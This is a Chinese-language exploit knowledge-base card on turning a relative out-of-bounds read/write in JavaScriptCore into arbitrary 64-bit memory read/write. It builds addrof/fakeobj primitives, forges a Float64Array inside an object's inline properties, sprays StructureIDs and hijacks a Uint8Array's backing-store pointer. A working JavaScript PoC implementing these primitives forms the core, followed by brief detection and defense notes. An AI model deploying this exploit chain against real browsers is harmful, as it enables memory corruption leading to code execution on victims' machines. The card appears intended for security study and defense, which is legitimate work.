---
id: binary-pwn-browser-jsc-fake-typedarray-structureid-spray-arb-rw
title: JavaScriptCore 相对越界读写升级任意读写：相邻 JSArray 构造 addrof/fakeobj，JSObject 内联字段伪造 Float64Array + StructureID 喷射猜解（instanceof 校验），fakearray[2] 改写 utarget 后备存储指针
type: scenario
domain: binary
path: binary/pwn/browser
technique: jsc-fake-typedarray-structureid-spray-arb-rw
tags:
- browser
- javascriptcore
- jsc
- webkit
- addrof
- fakeobj
- typedarray
- structure-id
- arbitrary-read-write
- oob
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1454
  verified_at: '2026-12-21T04:46:52+08:00'
  notes: 已对照原文及图 01/02/03 核对：相对越界读写→addrof/fakeobj→JSObject 内联 4 槽伪 TypedArray→StructureID 喷射猜解 + instanceof 校验→fakearray[2] 改 utarget m_vector（+0x10）得任意 R/W，PoC 与原文一致；已按图 01/02 的标注修正 64 位槽 m_mode/m_length 两半的对应描述。
url: /docs/binary/pwn/browser/binary-pwn-browser-jsc-fake-typedarray-structureid-spray-arb-rw/
draft: false
kb_aliases:
- JSC 相对读写升级任意读写
- JavaScriptCore addrof fakeobj
- JSObject 内联属性伪造 TypedArray
- StructureID 喷射猜解
- structure id guess 0x200
- 伪造 TypedArray backing store 指针
- fakearray[2] 改 utarget m_vector
- JSC 任意读写原语
---

## 一句话结论

在 JavaScriptCore 中，畸形（如 UAF 得到的）JSArray 提供的相对越界读写受 `length` 为 32 位有符号整数所限、只能向前索引 0~0x7FFFFFFF；把普通 JSArray（oob_target）放在越界范围后方，用相对读写把它 [0] 槽的 JSValue 当 double 读出并按位模式解成 64 位整数即得对象地址（addrof），把地址当 double 写回该槽再读回即把任意地址当对象（fakeobj）；随后在普通 JSObject 的 4 个内联属性里布置假 TypedArray 的 JSCell/butterfly/backing store/长度标志，用 StructureID 喷射 + `instanceof Float64Array` 校验猜出合法 structureID（如 0x200），并让 backing store 字段指向真实 Uint8Array（utarget）对象——`fakearray[2]` 恰好落在 utarget 的 m_vector 字段（对象 +0x10）上，改它即把 utarget 的后备存储指向任意地址，得到任意 64 位读写。

## 原理

- **相对 R/W 的局限**：JSC 的 JSArray `length` 按 32 位有符号整数存储与使用，越界索引只能取 0~0x7FFFFFFF 的“向前”范围（原文示例 `oob_array[-1]`、`oob_array[0xFFFFFFFF]`、`oob_array[0xFFFFFFFFFFF]` 均为 undefined），无法覆盖运行时 64 位地址空间的绝大部分。
- **TypedArray 结构**：JSC 的 TypedArray（Uint8Array/Float64Array 等，调试器图 01 中为 JSArrayBufferView/JSUint8Array）包含：JSCell、未使用的 butterfly 指针、指向后备存储（backing store）的指针（图中 m_vector，是真实堆指针）、长度与模式（m_length/m_mode 合在一个 64 位字段）。覆盖 m_vector 后，对其元素 0 的读写就落在任意地址——这是任意 R/W 最直接的来源。
- **为什么用伪造对象而不是堆风水**：要在畸形 JSArray 之后恰好分配到真实 TypedArray 需要精确的堆布局；原文不研究 JSC 堆与 GC 算法，改用公开的“伪造对象”技术——普通 JSObject 的内联属性按每属性 8 字节顺序存放，把 4 个属性当作假对象的 4 个 64 位槽即可，确定性与可靠性更高。
- **addrof / fakeobj**：把 oob_target（普通 JSArray）的 butterfly 放在坏数组 butterfly 之后；`oob_target[0] = x` 把 x 的 JSValue 写入其 butterfly[0]，用 `oob_array[oob_target_index]` 越界读到该槽，按 IEEE754 位模式解成 64 位整数即 x 的地址（原文截图打印 `Obj addr + 16 = 0x00007f…` 形态的未带标签地址）。反向把地址以 double 写入该槽，`oob_target[0]` 读回即得到“地址上的对象”。
- **假 JSCell 与 structureID**：JSC 依据 JSCell 头部的 32 位 structureID 查 Structure 表决定对象类型。伪造 JSCell 的难点是不知道 Float64Array 的 structureID；由于 JSC 的低层机制，新建 Float64Array 并至少添加一个自定义属性就会为其分配一个新 Structure（新 structureID）。循环喷射 0x1000 个（每个加一个随机命名属性）后，候选 ID（如 0x200）有较大概率命中所喷射的某个 Float64Array Structure；在伪造对象上调用 `instanceof Float64Array` 可以安全校验猜测——返回 true 即猜中，猜错不会导致崩溃。
- **假 TypedArray 的四个槽**（原文容器）：
  - a：JSCell = `0x0118270000000200`（structureID 猜 0x200；其余字节依次为 indexing type 0、m_type 0x27（float array）、m_flags 0x18（OverridesGetOwnPropertySlot）、m_cellState 1（NewWhite））
  - b：butterfly（未用，可填 false）
  - c：backing store 字段 = 真实的 Uint8Array 对象（utarget）
  - d：长度与标志 = `0x0001000000000010`（原文注释 Length and flags；图 01/02 把该 64 位槽标成 m_mode + m_length 两半——左半高 32 位标 m_mode、右半低 32 位标 m_length：图中真实 TypedArray 为 `0x0002000000000010`，即 m_mode=0x00020000、m_length=0x10；伪造对象用 `0x0001000000000010`，即 m_mode=0x00010000、m_length=0x10）
- **为什么 fakearray[2] 有效**：假 TypedArray 的 backing store 字段指向 utarget 对象本身，假对象按 Float64Array 解释，元素 2 的地址 = utarget 对象地址 + 2×8 = utarget+0x10，正是 utarget 的 m_vector 字段（JSCell 8 字节 + butterfly 8 字节之后）。因此 `fakearray[2] = addr` 即改写 utarget 的后备存储指针，此后 `utarget[0..7]` 的字节读写直达 addr。
- **read64 / write64 / set**：都先 `fakearray[2] = addr.asDouble()`，再经 utarget 读或写 8 字节。

## 触发条件

- 已有一个可越界（相对）读写的畸形 JSArray（原文由系列上篇的 UAF 路线构造，本部分不含其构造方法）；其越界索引只能向前 0~0x7FFFFFFF。
- 能执行任意 JS，目标为启用 JIT 的 JavaScriptCore。
- oob_target 的 butterfly 位于坏数组越界可及范围内，且 oob_target_index 已知或可实测。
- structureID 猜解依赖目标引擎的 structureID 分配可预测（大量喷射的 Float64Array Structure 落在猜测 ID 上）；若引擎启用 StructureID 随机化，喷射猜解需另行绕过；猜错需换候选 ID 重试。

## 利用步骤

1. 建立相对越界视图：坏数组 oob_array（length 32 位限制、仅正向）与普通数组 oob_target 相邻，确定 oob_target 第一元素在 oob_array 里的越界下标 oob_target_index。
2. 实现 addrof：`oob_target[0] = x; return Int64.fromDouble(oob_array[oob_target_index])`。
3. 实现 fakeobj：`oob_array[oob_target_index] = addr.asDouble(); return oob_target[0]`。
4. 结构喷射：循环 0x1000 次 `let a = new Float64Array(1); a[randomString()] = 1337;`，用随机名自定义属性迫使每个数组分配新 Structure。
5. 布置容器：`utarget = new Uint8Array(0x10000)`，容器 JSObject `{a: jscell.asDouble(), b: false, c: utarget, d: 长度标志.asDouble()}`。
6. 用 fakeobj 指向容器内联属性起始处（对象头 JSCell+butterfly 共 0x10 字节之后）得到 fakearray，用 `fakearray instanceof Float64Array` 校验 structureID 猜测，不对就换候选 ID 重试（原文运行输出 `Matched structure id!`）。
7. 实现 prims.set / read64 / write64（fakearray[2] 改 utarget 的 m_vector）。
8. 至此获得对进程 64 位地址空间的任意读写，可进入 JIT 页覆写等收尾。

## PoC

```javascript
// 前置：oob_array 为可越界读写的畸形 JSArray（相对读写，见触发条件），
//       oob_target 为 butterfly 落在其后方、可被越界读到的普通 JSArray，
//       oob_target_index 为实测越界下标

prims.addrof = function(x) {
    oob_target[0] = x;                                    // 把对象 JSValue 写入 oob_target 的 butterfly[0]
    return Int64.fromDouble(oob_array[oob_target_index]); // 从越界视图读回并按位模式解码
};

prims.fakeobj = function(addr) {
    oob_array[oob_target_index] = addr.asDouble();        // 把地址写进 oob_target 的 butterfly[0]
    return oob_target[0];                                 // 读回即“地址上的对象”
};

let utarget = new Uint8Array(0x10000);
utarget[0] = 0x41;

// 在普通 JSObject 的内联属性里伪造 Float64Array
// JSCell：structureID 猜 0x200；[indexing type 0][m_type 0x27 float array][m_flags 0x18][m_cellState 1]
let jscell = new Int64('0x0118270000000200');
obj = {
    'a': jscell.asDouble(),                          // JSCell
    'b': false,                                      // Butterfly（未用）
    'c': utarget,                                    // 后备存储字段 -> utarget 对象
    'd': new Int64('0x0001000000000010').asDouble()  // Length and flags
};

// 喷射 structureID：给每个 Float64Array 加一个随机名属性以分配新 Structure
function sprayStructures() {
  function randomString() {
      return Math.random().toString(36).replace(/[^a-z]+/g, '').substr(0, 5);
  }
  for (let i = 0; i < 0x1000; i++) {
      let a = new Float64Array(1);
      a[randomString()] = 1337;
      structs.push(a);
  }
}

// 取容器内联区起点的假对象：fakearray = prims.fakeobj(prims.addrof(obj).add(0x10));
// 用 fakearray instanceof Float64Array 校验 structureID 猜测（命中即返回 true）

prims.set = function(addr, arr) {          // 任意写一段字节
    fakearray[2] = addr.asDouble();        // 改写 utarget 的 m_vector（utarget 对象 +0x10）
    utarget.set(arr);
};

prims.read64 = function(addr) {            // 任意读 8 字节
    fakearray[2] = addr.asDouble();
    let bytes = Array(8);
    for (let i = 0; i < 8; i++) bytes[i] = utarget[i];
    return new Int64(bytes);
};

prims.write64 = function(addr, value) {    // 任意写 8 字节
    fakearray[2] = addr.asDouble();
    utarget.set(value.bytes);
};
```

## 变体与关联

- **变体（堆风水直改）**：不做伪造对象，直接在畸形 JSArray 后方分配真实 TypedArray，用相对写覆盖其 backing store 指针；原文因不做堆/GC 研究、难以稳定命中而放弃，改用伪造对象。
- **关联（同系列下一步）**：[[binary-pwn-browser-jsc-jsfunction-unpoisoned-jit-pointer-shellcode-overwrite]]——拿到任意读写后遍历 JSFunction 取未中毒 JIT 页指针并写 shellcode 实现代码执行。
- **关联（JSC 同族链）**：[[binary-pwn-browser-jsc-boxdouble-purifynan-fakeobj-jit-rwx]]（另一漏洞入口的 JSC addrof/fakeobj → 任意读写 → JIT RWX）、[[binary-pwn-browser-webkit-cve-2018-4441-shiftcount-arraystorage-oob-wasm-shellcode]]、[[binary-pwn-browser-webkit-cve-2020-9802-arithnegate-cse-oob-jit-shellcode]]（同为 JSC 数组越界 → addrof/fakeobj/伪造对象，后者还涉及 StructureID 泄露/随机化绕过）。
- **关联（其它引擎同类手法）**：[[binary-pwn-browser-v8-fake-array-jstypedarray-dataptr-aar-aaw]]（V8 伪造数组改 JSTypedArray data_ptr）、[[binary-pwn-browser-v8-onheap-float64array-backingstore-base-pointer-arb-rw]]（V8 相对 OOB 改堆上 Float64Array backing store 字段）、[[binary-pwn-browser-chakracore-adjustobjtype-auxslots-oob-segment-addrof-fakeobj-arb-rw]]（ChakraCore addrof/fakeobj 骨架）。
- **边界**：本卡起点是“已有相对越界读写”，不包含上篇 UAF 的触发；假对象依赖对象头、内联属性与 StructureID 表的具体布局，跨版本需重新核对；structureID 猜解是概率性的，需 instanceof 校验并可能重试。

## 检测与防御

- **防御**：修复源头 UAF（GC 竞态类问题）；JSC 启用 Gigacage、StructureID 随机化（增大结构 ID 猜解难度）、JIT 页 W^X 与浏览器沙箱；对对象类型做完整性校验。
- **检测**：JS 侧大量 `new Float64Array(1)` 并动态添加随机名属性（结构喷射特征）、对伪造对象反复做 `instanceof` 探测；内存中出现伪造 JSCell（`structureID` 猜解值 + m_type 0x27 / m_flags 0x18 组合）或 TypedArray 的 m_vector 指向非 buffer 对象；越界读写引发的引擎崩溃报告聚集。
